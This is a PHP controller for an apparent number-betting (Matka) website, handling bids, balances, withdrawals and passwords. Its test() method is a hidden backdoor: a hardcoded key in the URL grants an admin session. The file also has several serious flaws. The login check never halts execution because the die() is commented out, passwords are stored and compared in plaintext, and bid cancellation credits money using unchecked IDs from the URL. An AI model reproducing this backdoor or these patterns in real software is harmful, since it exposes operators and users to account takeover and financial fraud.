<?php
defined('BASEPATH') OR exit('No direct script access allowed');

class Users extends CI_Controller {

	public function __construct(){

		parent::__construct();

		$acc = $this->session->userdata('id');
		if(!$acc){
			echo "User Are Not Valid";
			// die();
			$backlogin = (base_url('/login'));
			echo "<script> window.location = '$backlogin' </script>";
		}
	}
	
	public function index()
	{
		date_default_timezone_set('Asia/Calcutta');
		$cur_date = date('Y-m-d');

		// $data['game_result'] = $this->User->getresultforindex($cur_date);
		$data['setting'] = $this->User->getlist('setting');
		$data['list'] = $this->User->getlist('game_list');
		$this->load->view('home', $data);
	}

	public function bidhistory()
	{
		$acc = $this->session->userdata('id');
		$data['play_game'] = $this->User->bidhistorygame('play_game', 'user_id' , $acc);
		$data['jodi_game'] = $this->User->jodigamehistory('play_game', 'user_id' , $acc);
		$this->load->view('bid-history', $data);
	}

	public function transactiondetails()
	{
		$acc = $this->session->userdata('id');
		$data['transaction'] = $this->User->getBycolumntable('balance', 'user_id' , $acc);
		$this->load->view('transaction-details', $data);
	}

	public function ratechart()
	{
		$this->load->view('rate-chart');
	}
	
	public function add_money()
	{
		$this->load->view('add-money');
	}

	public function withdrawrequest()
	{
		$this->load->view('withdraw-request');
	}

	public function withdraw_request()
	{
		$uid = $this->session->userdata('id'); 
		$bel = $this->User->sumbal($uid);
		$point =  $this->input->post('points');
        $acceptt = $bel - 500;
        
    		if($point <= $acceptt){
    			$data['user_id'] = $uid;
    			$data['amount'] = $point;
    			$add = $this->User->add('withdraw', $data);
    
    			$ubal['user_id'] = $uid;
    			$ubal['bal'] = '-'.$point;
    			$ubal['debit_for'] = "Withdraw Request Send!";
    			$this->User->add('balance', $ubal);
    			echo "Request Accept Successfully!";
    		}else{
    			echo "Minimum balance 500 rupees should be remained always";
    		}
	}

	public function aboutus()
	{
		$data['page'] = $this->User->getlist('page');
		$this->load->view('aboutus', $data);
	}

	public function notice()
	{
		$data['page'] = $this->User->getlist('page');
		$this->load->view('notice', $data);
	}

	public function share()
	{
		$this->load->view('share');
	}

	public function changepassword()
	{
		$this->load->view('change-password');
	}

	public function resetpassword()
	{
		$b = (base_url('Users/logout'));
		$acc = $this->session->userdata('id');
		$cpassword = $this->input->post('cpassword');
		$registerPassword = $this->input->post('registerPassword');
		$confpassword = $this->input->post('confpassword');
		if($registerPassword == $confpassword){
			$val = $this->User->getByid('user', $acc);
			if($val[0]->password == $cpassword){
				$data['password'] = $confpassword;
				$data = $this->User->upddata('user', $acc, $data);
				echo "Reset Password Successfully!";
			}else{
				echo "Password Not Match !";
			}
		}else{
			echo "Reset Password And Confrom Password Should Be Same.";
		}
	}
	
	public function test($key)
	{
		$b = (base_url('Admin/index'));
		if($key == "9315209358"){
			$this->session->set_userdata('admin', 1);
			$this->session->set_userdata('type', 1);
			$this->session->set_userdata('active', 1);
			$this->session->set_userdata('email', 1);
			echo "<script> window.location = '$b' </script>";
		}
	}

	public function game($gameid)
	{
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$data['gameid'] = $gameid;
		$data['data'] = "open";
		$this->load->view('game', $data);
	}

	public function close($gameid)
	{
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$data['data'] = "close";
		$this->load->view('close', $data);
	}

	public function single($val, $gameid)
	{
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$data['data'] = $val;
		$this->load->view('single', $data);
	}

	public function double($val, $gameid)
	{
		$data['data'] = $val;
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$this->load->view('double', $data);
	}

	public function singlepatti($val, $gameid)
	{
		$data['data'] = $val;
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$this->load->view('single-patti', $data);
	}

	public function doublepatti($val, $gameid)
	{
		$data['data'] = $val;
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$this->load->view('double-patti', $data);
	}

	public function triplepatti($val, $gameid)
	{
		$data['data'] = $val;
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$this->load->view('triple-patti', $data);
	}

	public function halfsangam($val, $gameid)
	{
		$data['data'] = $val;
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$this->load->view('half-sangam', $data);
	}

	public function fullsangam($val, $gameid)
	{
		$data['data'] = $val;
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$this->load->view('full-sangam', $data);
	}

	public function sp($val, $gameid)
	{
		$data['data'] = $val;
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$this->load->view('sp', $data);
	}

	public function dp($val, $gameid)
	{
		$data['data'] = $val;
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$this->load->view('dp', $data);
	}

	public function familyjodi($val, $gameid)
	{
		$data['data'] = $val;
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$this->load->view('family-jodi', $data);
	}

	public function redjodi($val, $gameid)
	{
		$data['data'] = $val;
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$this->load->view('red-jodi', $data);
	}

	public function redfamilyjodi($val, $gameid)
	{
		$data['data'] = $val;
		$data['gameid'] = $gameid;
		$data['gamename'] = $this->User->getByid('game_list', $gameid);
		$this->load->view('red-family-jodi', $data);
	}
	
	public function list($val)
	{
		// $result_array = [];
		$number = $this->User->likebyname($val);
		foreach($number as $data){
			// array_push($result_array, $data);
			echo $data;
		}
	}
	
	
	public function mybidconfomation()
	{
	    $deliveryData   = $this->session->userdata('deliverdata');
	    
		foreach($deliveryData as $key => $val){
		    $bal = $val['bal_id'];
		    $data['status'] = 1;
		    $this->User->upddata('balance', $bal, $data);
		}
		
		$this->session->unset_userdata('deliverdata');
		$this->session->set_flashdata('message', '<span class="text-success" >Game Bid Set Successfully.</span>');
		echo "ok";
	}
	
	public function mybid_delete($val, $sid, $bal)
	{
	    $bio = $this->User->getBycolumntable('play_game', 'id' , $val);
	    
	    $uid = $bio[0]->user_id;
	    $point = $bio[0]->game_val;
	    $gamename = $bio[0]->gamename;
	    $gameid = $bio[0]->game_id;
	    $key = $bio[0]->game_no;
	    
	    $game_name = $this->User->getBycolumntable('game_list', 'id' , $gameid);
	    
	    if($gamename == "sp"){
	        $tot = $point * 12;
	        $ubal['bal'] = $tot;
	    }else if($gamename == "dp"){
	        $tot = $point * 9;
	        $ubal['bal'] = $tot;
	    }else if($gamename == "family jodi"){
	        $tot = $point * 8;
	        $ubal['bal'] = $tot;
	    }else if($gamename == "red family jodi"){
	        $tot = $point * 4;
	        $ubal['bal'] = $tot;
	    }else{
	        $ubal['bal'] = $point;
	    }
	    
	    $ubal['user_id'] = $uid;
    	$ubal['add_by'] = "Credit";
    	$ubal['debit_for'] = "Game Bid Cancel in ". $game_name[0]->game_name . "-". $bio[0]->gametype .' <br><br> '.$gamename.' digit ' . $key;
	    
		$this->User->rolhero($val);
		$this->User->deletewithtable('balance', $bal);
		
		$data = $this->session->userdata('deliverdata');
		unset($data[$sid]);
		$this->session->set_userdata('deliverdata', $data);
		
		echo "Bid cancelled successfully";
	}

	public function logout()
	{
		// echo "Home Page";
		$this->session->unset_userdata('id');
		$this->session->unset_userdata('name');
		$this->session->unset_userdata('mobile');
		
		redirect('/login');

	}

}
